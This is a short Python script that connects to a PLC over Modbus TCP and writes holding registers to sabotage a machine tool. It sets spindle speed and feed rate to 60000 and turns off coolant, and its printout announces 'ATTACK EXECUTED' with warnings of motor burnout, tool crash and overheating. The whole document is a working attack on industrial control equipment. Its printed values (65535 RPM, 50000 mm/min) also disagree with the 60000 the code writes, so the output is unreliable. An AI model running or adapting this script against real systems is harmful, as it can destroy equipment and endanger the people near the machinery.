from pymodbus.client.sync import ModbusTcpClient

PLC_IP = '172.24.222.154'  

client = ModbusTcpClient(PLC_IP, port=502)
connection = client.connect()

print(f'Connected: {connection}')

if not connection:
    print('ERROR: Could not connect to PLC.')
else:
    
    orig = client.read_holding_registers(0, 3, unit=1)
    print('=== BEFORE ATTACK ===')
    print(f'  Spindle RPM : {orig.registers[0]}')
    print(f'  Feed Rate   : {orig.registers[1]} mm/min')
    print(f'  Coolant     : {orig.registers[2]}')

    # Execute attack
    client.write_register(0, 60000, unit=1)  
    client.write_register(1, 60000, unit=1)  
    client.write_register(2, 0,     unit=1)  

    print('\n=== ATTACK EXECUTED ===')
    print('  Spindle set to 65535 RPM  → motor burnout risk!')
    print('  Feed rate set to 50000 mm/min → tool crash!')
    print('  Coolant disabled          → overheating!')

    # Verify tampered values
    v = client.read_holding_registers(0, 3, unit=1)
    print('\n=== AFTER ATTACK ===')
    print(f'  Spindle RPM : {v.registers[0]}')
    print(f'  Feed Rate   : {v.registers[1]} mm/min')
    print(f'  Coolant     : {v.registers[2]}')

client.close()